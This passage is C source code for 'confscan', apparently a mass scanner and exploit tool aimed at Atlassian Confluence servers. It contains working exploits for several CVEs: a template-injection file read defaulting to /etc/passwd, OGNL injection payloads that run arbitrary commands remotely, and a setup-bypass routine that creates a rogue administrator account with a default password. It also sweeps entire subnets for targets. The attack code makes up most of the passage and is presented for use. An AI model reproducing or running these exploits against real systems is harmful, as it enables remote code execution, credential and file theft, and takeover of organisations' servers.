    char uri[1024], escaped[2048], body[3072], extra[512];
    size_t i, o = 0;
    HttpResponse resp;
    int ok;

    if (strstr(file, "://") || !strncmp(file, "../", 3))
        snprintf(uri, sizeof(uri), "%s", file);
    else if (file[0] == '/')
        snprintf(uri, sizeof(uri), "file://%s", file);
    else
        snprintf(uri, sizeof(uri), "file:///%s", file);

    for (i = 0; uri[i] && o + 2 < sizeof(escaped); i++) {
        if (uri[i] == '"' || uri[i] == '\\') escaped[o++] = '\\';
        if (uri[i] == '\r' || uri[i] == '\n') return 0;
        escaped[o++] = uri[i];
    }
    escaped[o] = 0;
    snprintf(body, sizeof(body),
        "{\"contentId\":\"786458\",\"macro\":{\"name\":\"widget\",\"body\":\"\","
        "\"params\":{\"url\":\"https://www.viddler.com/v/23464dc6\","
        "\"width\":\"1000\",\"height\":\"1000\",\"_template\":\"%s\"}}}", escaped);

    snprintf(extra, sizeof(extra),
             "Content-Type: application/json; charset=utf-8\r\n"
             "Referer: http://%s:%d/pages/resumedraft.action\r\n", r->host, r->port);
    if (http_req(r->host, r->port, "POST", "/rest/tinymce/1/macro/preview",
                 extra, body, r->eff_timeout, &resp) != 0)
        return 0;
    ok = resp.status == 200 && resp.rawlen > resp.hdrlen &&
         !stristr_(resp.raw + resp.hdrlen, "Unable to render") &&
         !stristr_(resp.raw + resp.hdrlen, "Error rendering");
    if (ok) {
        size_t n = resp.rawlen - resp.hdrlen;
        if (n > 8192) n = 8192;
        printf("  %s[+]%s file: %s\n%.*s%s\n", col(C_GRN), col(C_RST), file,
               (int)n, resp.raw + resp.hdrlen, n == 8192 ? "\n  [output truncated]" : "");
    }
    resp_free(&resp);
    return ok;
}

static int exec_26084_once(HostResult *r, const char *core, char *out, size_t outsz)
{
    static const char *paths[] = {
        "/pages/doenterpagevariables.action",
        "/pages/createpage-entervariables.action"
    };
    char raw[4600], enc[8192], body[8500];
    int i;

    snprintf(raw, sizeof(raw), "\\u0027+{%s}+\\u0027", core);
    url_encode(raw, enc, sizeof(enc));
    snprintf(body, sizeof(body), "queryString=%s", enc);
    for (i = 0; i < 2; i++) {
        HttpResponse resp;
        if (http_req(r->host, r->port, "POST", paths[i], NULL, body,
                     r->eff_timeout, &resp) != 0)
            continue;
        if (hdr_get(resp.raw, resp.hdrlen, "X-Cmd-Response", out, outsz)) {
            resp_free(&resp);
            return 1;
        }
        resp_free(&resp);
    }
    return 0;
}

static int exec_22527_once(HostResult *r, const char *core, char *out, size_t outsz)
{
    static const char label[] =
        "label=\\u0027%2b#request\\u005b\\u0027.KEY_velocity.struts2.context\\u0027\\u005d."
        "internalGet(\\u0027ognl\\u0027).findValue(#parameters.x,{})%2b\\u0027&x=";
    char enc[8192], body[8500];
    HttpResponse resp;
    int ok;

    url_encode(core, enc, sizeof(enc));
    snprintf(body, sizeof(body), "%s%s", label, enc);
    if (http_req(r->host, r->port, "POST", "/template/aui/text-inline.vm",
                 NULL, body, r->eff_timeout, &resp) != 0)
        return 0;
    ok = hdr_get(resp.raw, resp.hdrlen, "X-Cmd-Response", out, outsz);
    resp_free(&resp);
    return ok;
}

static int exploit_26084(HostResult *r, const char *cmd)
{
    char arg[2048], core[4096], out[4096];
    int i;

    command_argument(cmd, arg, sizeof(arg));
    for (i = 0; i < 3; i++) {
        make_exec_core(i, arg, "com.opensymphony.webwork.ServletActionContext",
                       core, sizeof(core));
        if (exec_26084_once(r, core, out, sizeof(out))) {
            printf("  %s[+]%s output: %s%s%s  %s(payload #%d)%s\n",
                   col(C_GRN), col(C_RST), col(C_YEL), out, col(C_RST),
                   col(C_DIM), i + 1, col(C_RST));
            return 1;
        }
    }
    printf("  %s[-]%s all payload variants failed\n", col(C_RED), col(C_RST));
    return 0;
}

static int exploit_22527(HostResult *r, const char *cmd)
{
    char arg[2048], core[4096], out[4096];
    int i;

    command_argument(cmd, arg, sizeof(arg));
    for (i = 0; i < 3; i++) {
        make_exec_core(i, arg, "org.apache.struts2.ServletActionContext",
                       core, sizeof(core));
        if (exec_22527_once(r, core, out, sizeof(out))) {
            printf("  %s[+]%s output: %s%s%s  %s(payload #%d)%s\n",
                   col(C_GRN), col(C_RST), col(C_YEL), out, col(C_RST),
                   col(C_DIM), i + 1, col(C_RST));
            return 1;
        }
    }
    printf("  %s[-]%s all payload variants failed\n", col(C_RED), col(C_RST));
    return 0;
}

static int exploit_26134(HostResult *r, const char *cmd)
{
    char expr[4100];
    char out[4096];
    char arg[2048];
    int  i;

    command_argument(cmd, arg, sizeof(arg));

    for (i = 0; i < 3; i++) {
        char core[4096];
        make_exec_core(i, arg, "com.opensymphony.webwork.ServletActionContext",
                       core, sizeof(core));
        snprintf(expr, sizeof(expr), "${%s}", core);
        if (ognl_exec_once(r, expr, out, sizeof(out))) {
            printf("  %s[+]%s output: %s%s%s  %s(payload #%d)%s\n",
                   col(C_GRN), col(C_RST), col(C_YEL), out, col(C_RST),
                   col(C_DIM), i + 1, col(C_RST));
            return 1;
        }
        if (g_cfg.verbose)
            printf("  %s[-]%s payload #%d produced no output\n",
                   col(C_DIM), col(C_RST), i + 1);
    }

    printf("  %s[-]%s all payload variants failed\n", col(C_RED), col(C_RST));
    return 0;
}

/* ------------------------------------------------------------------ */
/* 利用 CVE-2023-22515                                                 */
/* ------------------------------------------------------------------ */
static int exploit_22515(HostResult *r, const char *user, const char *pass,
                         char *outmsg, size_t outsz)
{
    HttpResponse resp;
    char body[1024];
    char eu[128], ep[128];
    int  tmo = r->eff_timeout;

    snprintf(outmsg, outsz, "no response");

    url_encode(user, eu, sizeof(eu));
    url_encode(pass, ep, sizeof(ep));

    /* 1. setupComplete=false */
    if (http_req(r->host, r->port, "GET",
                 "/server-info.action?bootstrapStatusProvider.applicationConfig.setupComplete=false",
                 NULL, NULL, tmo, &resp) != 0) {
        snprintf(outmsg, outsz, "step1 connect failed");
        return 0;
    }
    if (resp.status != 200 && resp.status != 302 && resp.status != 303) {
        snprintf(outmsg, outsz, "step1 status=%d (probably patched)", resp.status);
        resp_free(&resp);
        return 0;
    }
    resp_free(&resp);

    /* 2. 向导页必须可访问 */
    if (http_req(r->host, r->port, "GET", "/setup/setupadministrator-start.action",
                 NULL, NULL, tmo, &resp) != 0) {
        snprintf(outmsg, outsz, "step2 connect failed");
        return 0;
    }
    if (resp.status != 200) {
        snprintf(outmsg, outsz, "step2 status=%d", resp.status);
        resp_free(&resp);
        return 0;
    }
    resp_free(&resp);

    /* 3. 创建管理员 */
    snprintf(body, sizeof(body),
             "username=%s&fullName=confpwn&email=%s@confpwn.local"
             "&password=%s&confirm=%s&setup-next-button=Next",
             eu, eu, ep, ep);
    if (http_req(r->host, r->port, "POST", "/setup/setupadministrator.action",
                 "X-Atlassian-Token: no-check\r\n", body, tmo, &resp) != 0) {
        snprintf(outmsg, outsz, "step3 connect failed");
        return 0;
    }
    resp_free(&resp);

    /* 4. 登录 */
    snprintf(body, sizeof(body),
             "os_username=%s&os_password=%s&login=Log+in&os_destination=%%2Findex.action",
             eu, ep);
    if (http_req(r->host, r->port, "POST", "/dologin.action",
                 "X-Atlassian-Token: no-check\r\n", body, tmo, &resp) != 0) {
        snprintf(outmsg, outsz, "step4 connect failed");
        return 0;
    }

    {
        char cookie[600];
        int got = hdr_get(resp.raw, resp.hdrlen, "Set-Cookie", cookie, sizeof(cookie));
        resp_free(&resp);

        if (!got) {
            snprintf(outmsg, outsz, "login failed (no Set-Cookie)");
            return 0;
        }
        {
            char ck[700], *semi;
            snprintf(ck, sizeof(ck), "Cookie: %s\r\n", cookie);
            semi = strchr(ck, ';');
            if (semi) snprintf(semi + 1, sizeof(ck) - (size_t)(semi + 1 - ck), "\r\n");

            if (http_req(r->host, r->port, "GET", "/welcome.action", ck, NULL,
                         tmo, &resp) == 0) {
                if (stristr_(resp.raw, "administration") ||
                    stristr_(resp.raw, "log out") ||
                    stristr_(resp.raw, "logout"))
                    snprintf(outmsg, outsz, "%s / %s", user, pass);
                else
                    snprintf(outmsg, outsz, "login ok but /welcome.action not admin");
                resp_free(&resp);
            } else {
                snprintf(outmsg, outsz, "verify failed");
            }
        }
    }

    resp_free(&resp);   /* 兜底，防止未初始化路径 */
    return strstr(outmsg, " / ") != NULL;
}

/* ------------------------------------------------------------------ */
/* 打印                                                                */
/* ------------------------------------------------------------------ */
static void print_result(const HostResult *r)
{
    int i, any = 0;

    if (!r->reachable) {
        if (g_cfg.verbose)
            printf("%s[-]%s %s:%d connect failed\n",
                   col(C_DIM), col(C_RST), r->host, r->port);
        return;
    }
    if (!r->is_confluence) {
        /* 能连上但认不出来 —— 必须显示，否则用户只看到静默的 0 */
        if (r->bytes == 0)
            printf("%s[-]%s %s:%d connected but no HTTP data (try -w 15000)\n",
                   col(C_YEL), col(C_RST), r->host, r->port);
        else
            printf("%s[-]%s %s:%d not confluence (HTTP %d, %zu bytes)\n",
                   col(C_YEL), col(C_RST), r->host, r->port, r->status, r->bytes);
        return;
    }

    printf("%s[+]%s %s%s:%d%s  ", col(C_GRN), col(C_RST),
           col(C_CYN), r->host, r->port, col(C_RST));

    if (r->ver_ok)
        printf("Confluence %s%s%s (%s)  ",
               col(C_YEL), r->version, col(C_RST), r->server_type);
    else
        printf("Confluence ??.?.?  ");

    if (r->anon)       printf("anon ");
    if (r->signup)     printf("signup ");
    if (r->setup_open) printf("%ssetup-OPEN%s ", col(C_RED), col(C_RST));
    if (r->ognl26134)  printf("%sOGNL-eval%s ", col(C_RED), col(C_RST));
    printf("\n");

    for (i = 0; i < NCVES; i++) {
        if (!r->cve_hit[i]) continue;
        printf("    %s->%s %-14s %s", col(C_RED), col(C_RST),
               CVES[i].id, CVES[i].name);
        if (r->probe_ok[i])
            printf("  %s[probe confirmed]%s", col(C_RED), col(C_RST));
        else if (r->probe_done[i])
            printf("  %s[version only - probe did not fire]%s",
                   col(C_DIM), col(C_RST));
        else
            printf("  %s[version only - unverified]%s", col(C_DIM), col(C_RST));
        printf("\n");
        any = 1;
    }
    if (!any)
        printf("    %s-> no known CVE in this version range%s\n",
               col(C_DIM), col(C_RST));
    fflush(stdout);
}

/* ------------------------------------------------------------------ */
/* 线程                                                                */
/* ------------------------------------------------------------------ */
typedef struct {
    HostResult *arr;
    int         start;
    int         step;
    int         count;
} WorkerArg;

static
#ifdef _WIN32
DWORD WINAPI
#else
void *
#endif
worker_entry(void *arg)
{
    WorkerArg *w = (WorkerArg *)arg;
    int i;

    for (i = w->start; i < w->count; i += w->step) {
        HostResult *r = &w->arr[i];
        scan_host(r);
        output_lock();
        print_result(r);

        if (g_cfg.exploit && r->is_confluence) {
            if (strcmp(g_cfg.exploit, "3396") == 0) {
                if (cve_hit_by_id(r, "CVE-2019-3396")) {
                    printf("  %s[*]%s CVE-2019-3396  reading %s\n",
                           col(C_CYN), col(C_RST), g_cfg.file);
                    if (!exploit_3396(r, g_cfg.file))
                        printf("  %s[-]%s file read failed\n", col(C_RED), col(C_RST));
                }
            } else if (strcmp(g_cfg.exploit, "26084") == 0) {
                if (cve_hit_by_id(r, "CVE-2021-26084")) {
                    printf("  %s[*]%s CVE-2021-26084  cmd=\"%s\"\n",
                           col(C_CYN), col(C_RST), g_cfg.cmd);
                    exploit_26084(r, g_cfg.cmd);
                }
            } else if (strcmp(g_cfg.exploit, "26134") == 0) {
                if (cve_hit_by_id(r, "CVE-2022-26134")) {
                    printf("  %s[*]%s CVE-2022-26134  cmd=\"%s\"\n",
                           col(C_CYN), col(C_RST), g_cfg.cmd);
                    exploit_26134(r, g_cfg.cmd);
                }
            } else if (strcmp(g_cfg.exploit, "22515") == 0) {
                if (r->setup_open || cve_hit_by_id(r, "CVE-2023-22515")) {
                    char msg[256];
                    printf("  %s[*]%s CVE-2023-22515  creating admin\n",
                           col(C_CYN), col(C_RST));
                    if (exploit_22515(r, g_cfg.user, g_cfg.pass, msg, sizeof(msg)))
                        printf("  %s[+]%s admin: %s\n",
                               col(C_GRN), col(C_RST), msg);
                    else
                        printf("  %s[-]%s failed: %s\n",
                               col(C_RED), col(C_RST), msg);
                }
            } else if (strcmp(g_cfg.exploit, "22527") == 0) {
                if (cve_hit_by_id(r, "CVE-2023-22527")) {
                    printf("  %s[*]%s CVE-2023-22527  cmd=\"%s\"\n",
                           col(C_CYN), col(C_RST), g_cfg.cmd);
                    exploit_22527(r, g_cfg.cmd);
                }
            }
            fflush(stdout);
        }
        output_unlock();
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* 目标解析                                                            */
/* ------------------------------------------------------------------ */
static int   g_targets_n = 0;
static char  g_hosts[MAXTARGETS][MAXHOST];
static int   g_tport[MAXTARGETS];        /* -1 表示用全局 -p 端口列表 */

static void add_target(const char *host, int port)
{
    if (g_targets_n < MAXTARGETS) {
        snprintf(g_hosts[g_targets_n], MAXHOST, "%s", host);
        g_tport[g_targets_n] = port;
        g_targets_n++;
    }
}

/* 返回 0 成功；*port = -1 表示 URL 里没写端口 */
static int parse_url(const char *url, char *host, size_t hsz, int *port)
{
    const char *p = url;

    if (strncmp(p, "https://", 8) == 0) return -2;
    if (strncmp(p, "http://", 7) == 0) p += 7;
    else if (strstr(p, "://")) return -1;

    {
        const char *slash = strchr(p, '/');
        const char *colon = strchr(p, ':');
        size_t hlen;

        if (colon && (!slash || colon < slash)) {
            char *end = NULL;
            long value;

            errno = 0;
            value = strtol(colon + 1, &end, 10);
            if (errno || end == colon + 1 || (*end && *end != '/') ||
                value < 1 || value > 65535)
                return -1;
            hlen = (size_t)(colon - p);
            *port = (int)value;
        } else {
            hlen = slash ? (size_t)(slash - p) : strlen(p);
            *port = -1;
        }
        if (hlen == 0 || hlen >= hsz) return -1;
        memcpy(host, p, hlen);
        host[hlen] = 0;
    }
    return 0;
}

static void expand_cidr(const char *cidr)
{
    unsigned int a, b, c, d, mask, base, n, i;
    unsigned long long count;

    if (sscanf(cidr, "%u.%u.%u.%u/%u", &a, &b, &c, &d, &mask) != 5) {
        log_info("bad CIDR: %s", cidr);
        return;
    }
    if (a > 255 || b > 255 || c > 255 || d > 255 || mask > 32) {
        log_info("bad CIDR: %s", cidr);
        return;
    }

    base = (a << 24) | (b << 16) | (c << 8) | d;
    if (mask == 0)
        base = 0;
    else
        base &= 0xFFFFFFFFu << (32 - mask);
    count = 1ULL << (32 - mask);
    if (count > MAXTARGETS) {
        n = MAXTARGETS;
        log_info("CIDR capped to %d addresses", MAXTARGETS);
    } else {
        n = (unsigned int)count;
    }

    for (i = 0; i < n; i++) {
        unsigned int ip = base + i;
        char buf[32];
        snprintf(buf, sizeof(buf), "%u.%u.%u.%u",
                 (ip >> 24) & 0xFF, (ip >> 16) & 0xFF, (ip >> 8) & 0xFF, ip & 0xFF);
        add_target(buf, -1);
    }
}

/* ------------------------------------------------------------------ */
/* 帮助                                                                */
/* ------------------------------------------------------------------ */
static void usage(const char *prog)
{
    printf(
"confscan %s - Confluence fast recon / CVE matcher / exploit\n"
"\n"
"  -u URL        single target, e.g. http://10.10.20.90:8090\n"
"  -f FILE       target list (one host or URL per line)\n"
"  -r CIDR       scan a subnet, e.g. 10.10.20.0/24\n"
"  -p PORTS      ports, default 8090 (comma separated)\n"
"  -t N          threads, default 50 (max 512)\n"
"  -w MS         timeout in ms, default 3000 (auto x4 on slow hosts)\n"
"  -o FILE       write CSV result\n"
"  -v            verbose        -vv  dump raw request bytes\n"
"  --no-probe    skip all active probes (faster when exploiting)\n"
"  --no-color    disable ANSI color\n"
"\n"
"  -e MODE       exploit after scan: 3396 | 26084 | 26134 | 22515 | 22527\n"
"  -c CMD        command for 26084/26134/22527 (default: id)\n"
"  -F FILE       remote file for 3396 (default: /etc/passwd)\n"
"  -U USER       admin username for 22515 (default: confpwn)\n"
"  -P PASS       admin password for 22515 (default: P@ssw0rd123)\n"
"\n"
"  examples:\n"
"    %s -u http://10.10.20.90:8090\n"
"    %s -r 10.10.20.0/24 -t 300 -w 1000\n"
"    %s -u http://10.10.20.90:8090 -e 3396 -F /etc/passwd\n"
"    %s -u http://10.10.20.90:8090 -e 26084 -c id\n"
"    %s -u http://10.10.20.90:8090 -e 26134 -c whoami\n"
"    %s -u http://10.10.20.90:8090 -e 22515\n"
"    %s -u http://10.10.20.90:8090 -e 22527 -c id\n"
"\n", VERSION_STR, prog, prog, prog, prog, prog, prog, prog);
}

/* ------------------------------------------------------------------ */
/* main                                                                */
/* ------------------------------------------------------------------ */
int main(int argc, char **argv)
{
    int   i, nthreads, nports = 0, ports[32];
    char  url_arg[512]  = "";
    char  file_arg[512] = "";
    char  cidr_arg[64]  = "";
    char  out_arg[512]  = "";
    int   hosts_n = 0;
    size_t host_cap = 0;
    char **hostptr = NULL;
    int   *hostport = NULL;
    HostResult *results = NULL;

#ifdef _WIN32
    {
        WSADATA wsa;
        if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) {
            fprintf(stderr, "WSAStartup failed\n");
            return 1;
        }
    }
#endif
    enable_vt();

    ports[nports++] = 8090;

    for (i = 1; i < argc; i++) {
        const char *a = argv[i];
        if      (!strcmp(a, "-u") && i + 1 < argc) snprintf(url_arg,  sizeof(url_arg),  "%s", argv[++i]);
        else if (!strcmp(a, "-f") && i + 1 < argc) snprintf(file_arg, sizeof(file_arg), "%s", argv[++i]);
        else if (!strcmp(a, "-r") && i + 1 < argc) snprintf(cidr_arg, sizeof(cidr_arg), "%s", argv[++i]);
        else if (!strcmp(a, "-o") && i + 1 < argc) snprintf(out_arg,  sizeof(out_arg),  "%s", argv[++i]);
        else if (!strcmp(a, "-t") && i + 1 < argc) g_cfg.threads    = atoi(argv[++i]);
        else if (!strcmp(a, "-w") && i + 1 < argc) g_cfg.timeout_ms = atoi(argv[++i]);
        else if (!strcmp(a, "-e") && i + 1 < argc) g_cfg.exploit    = argv[++i];
        else if (!strcmp(a, "-c") && i + 1 < argc) g_cfg.cmd        = argv[++i];
        else if (!strcmp(a, "-F") && i + 1 < argc) g_cfg.file       = argv[++i];
        else if (!strcmp(a, "-U") && i + 1 < argc) g_cfg.user       = argv[++i];
        else if (!strcmp(a, "-P") && i + 1 < argc) g_cfg.pass       = argv[++i];
        else if (!strcmp(a, "-v"))  g_cfg.verbose = 1;
        else if (!strcmp(a, "-vv")) g_cfg.verbose = 2;
        else if (!strcmp(a, "--no-probe")) g_cfg.no_probe = 1;
        else if (!strcmp(a, "--no-color")) g_cfg.color = 0;
        else if (!strcmp(a, "-h") || !strcmp(a, "--help")) { usage(argv[0]); return 0; }
        else if (!strcmp(a, "-p") && i + 1 < argc) {
            const char *s = argv[++i];
            nports = 0;
            while (*s && nports < 32) {
                int v = 0;
                while (*s == ',' || *s == ' ') s++;
                if (!*s) break;
                while (isdigit((unsigned char)*s)) { v = v * 10 + (*s - '0'); s++; }
                if (v > 0) ports[nports++] = v;
            }
            if (!nports) ports[nports++] = 8090;
        }
        else { usage(argv[0]); return 1; }
    }

    if (g_cfg.threads < 1)     g_cfg.threads = 1;
    if (g_cfg.threads > 512)   g_cfg.threads = 512;
    if (g_cfg.timeout_ms < 100) g_cfg.timeout_ms = 100;
    if (g_cfg.exploit && strcmp(g_cfg.exploit, "3396") &&
        strcmp(g_cfg.exploit, "26084") && strcmp(g_cfg.exploit, "26134") &&
        strcmp(g_cfg.exploit, "22515") && strcmp(g_cfg.exploit, "22527")) {
        fprintf(stderr, "unknown exploit mode: %s\n", g_cfg.exploit);
        return 1;
    }

    /* ---- 收集目标 ---- */
    if (url_arg[0]) {
        char h[MAXHOST]; int p = -1;
        int rc = parse_url(url_arg, h, sizeof(h), &p);
        if (rc == 0)
            add_target(h, p);
        else {
            if (rc == -2)
                fprintf(stderr, "HTTPS is not supported by this build: %s\n", url_arg);
            else
                fprintf(stderr, "bad url: %s\n", url_arg);
            return 1;
        }
    }
    if (cidr_arg[0]) expand_cidr(cidr_arg);
    if (file_arg[0]) {
        FILE *fp = fopen(file_arg, "r");
        if (!fp) {
            fprintf(stderr, "cannot open %s\n", file_arg);
            return 1;
        }
        while (!feof(fp)) {
            char line[512];
            if (!fgets(line, sizeof(line), fp)) break;
            {
                char *s = line;
                char *e;
                while (*s == ' ' || *s == '\t') s++;
                e = s + strlen(s);
                while (e > s && (e[-1] == '\n' || e[-1] == '\r' ||
                                 e[-1] == ' ' || e[-1] == '\t')) *--e = 0;
                if (!*s || *s == '#') continue;
                {
                    char h[MAXHOST]; int p = -1;
                    if (parse_url(s, h, sizeof(h), &p) == 0) add_target(h, p);
                }
            }
        }
        fclose(fp);
    }

    if (!g_targets_n) { usage(argv[0]); return 1; }
    if (g_cfg.exploit && g_targets_n != 1) {
        fprintf(stderr, "exploit mode requires exactly one target\n");
        return 1;
    }

    /* ---- 展开 host × port ---- */
    for (i = 0; i < g_targets_n; i++)
        host_cap += (size_t)(g_tport[i] > 0 ? 1 : nports);
    hostptr = (char **)calloc(host_cap, sizeof(*hostptr));
    hostport = (int *)calloc(host_cap, sizeof(*hostport));
    if (!hostptr || !hostport) {
        fprintf(stderr, "oom\n");
        free(hostptr);
        free(hostport);
        return 1;
    }

    for (i = 0; i < g_targets_n; i++) {
        if (g_tport[i] > 0) {
            hostptr[hosts_n]  = g_hosts[i];
            hostport[hosts_n] = g_tport[i];
            hosts_n++;
        } else {
            int k;
            for (k = 0; k < nports; k++) {
                hostptr[hosts_n]  = g_hosts[i];
                hostport[hosts_n] = ports[k];
                hosts_n++;
            }
        }
    }
    if (!hosts_n) { free(hostptr); free(hostport); return 1; }

    results = (HostResult *)calloc((size_t)hosts_n, sizeof(HostResult));
    if (!results) {
        fprintf(stderr, "oom\n");
        free(hostptr);
        free(hostport);
        return 1;
    }

    for (i = 0; i < hosts_n; i++) {
        snprintf(results[i].host, MAXHOST, "%s", hostptr[i]);
        results[i].port        = hostport[i];
        results[i].eff_timeout = g_cfg.timeout_ms;
    }
    free(hostptr);
    free(hostport);

    log_info("targets=%d threads=%d timeout=%dms ports=%d exploit=%s",
             hosts_n, g_cfg.threads, g_cfg.timeout_ms, nports,
             g_cfg.exploit ? g_cfg.exploit : "none");

    /* ---- 起线程 ---- */
#ifdef _WIN32
    InitializeCriticalSection(&g_output_lock);
#endif
    nthreads = g_cfg.threads;
    if (nthreads > hosts_n) nthreads = hosts_n;
    {
        WorkerArg *wa = (WorkerArg *)calloc((size_t)nthreads, sizeof(WorkerArg));
#ifdef _WIN32
        HANDLE *th = (HANDLE *)calloc((size_t)nthreads, sizeof(HANDLE));
#else
        pthread_t *th = (pthread_t *)calloc((size_t)nthreads, sizeof(pthread_t));
#endif
        if (!wa || !th) { fprintf(stderr, "oom\n"); return 1; }

        for (i = 0; i < nthreads; i++) {
            wa[i].arr   = results;
            wa[i].start = i;
            wa[i].step  = nthreads;
            wa[i].count = hosts_n;
#ifdef _WIN32
            th[i] = CreateThread(NULL, 0, worker_entry, &wa[i], 0, NULL);
#else
            pthread_create(&th[i], NULL, worker_entry, &wa[i]);
#endif
        }
        for (i = 0; i < nthreads; i++) {
#ifdef _WIN32
            WaitForSingleObject(th[i], INFINITE);
            CloseHandle(th[i]);
#else
            pthread_join(th[i], NULL);
#endif
        }
        free(wa);
        free(th);
    }
#ifdef _WIN32
    DeleteCriticalSection(&g_output_lock);
#endif

    /* ---- 汇总 ---- */
    {
        int conf = 0, cvehits = 0, reached = 0;
        FILE *fp = NULL;

        if (out_arg[0]) {
            fp = fopen(out_arg, "w");
            if (fp) fprintf(fp, "host,port,version,anon,signup,setup_open,ognl,cves,confirmed\n");
        }

        for (i = 0; i < hosts_n; i++) {
            HostResult *r = &results[i];
            int k, first = 1;
            if (r->reachable) reached++;
            if (!r->is_confluence) continue;
            conf++;
            for (k = 0; k < NCVES; k++)
                if (r->cve_hit[k]) cvehits++;

            if (fp) {
                fprintf(fp, "%s,%d,%s,%d,%d,%d,%d,\"",
                        r->host, r->port, r->ver_ok ? r->version : "",
                        r->anon, r->signup, r->setup_open, r->ognl26134);
                for (k = 0; k < NCVES; k++) {
                    if (!r->cve_hit[k]) continue;
                    fprintf(fp, "%s%s", first ? "" : " ", CVES[k].id);
                    first = 0;
                }
                fprintf(fp, "\",\"");
                first = 1;
                for (k = 0; k < NCVES; k++) {
                    if (!r->probe_ok[k]) continue;
                    fprintf(fp, "%s%s", first ? "" : " ", CVES[k].id);
                    first = 0;
                }
                fprintf(fp, "\"\n");
            }
        }
        if (fp) { fclose(fp); log_info("CSV written to %s", out_arg); }

        printf("\n%s[*]%s done: %d target(s), %d reachable, %d confluence, %d CVE hit(s)\n",
               col(C_CYN), col(C_RST), hosts_n, reached, conf, cvehits);

        if (conf == 0) {
            if (reached == 0)
                printf("%s[!]%s nothing connected. target down / wrong port / filtered.\n",
                       col(C_YEL), col(C_RST));
            else
                printf("%s[!]%s host answered but was not identified as Confluence.\n"
                       "    try -v and raise timeout: -w 15000\n",
                       col(C_YEL), col(C_RST));
        }
    }

    free(results);
#ifdef _WIN32
    WSACleanup();
#endif
    return 0;
}

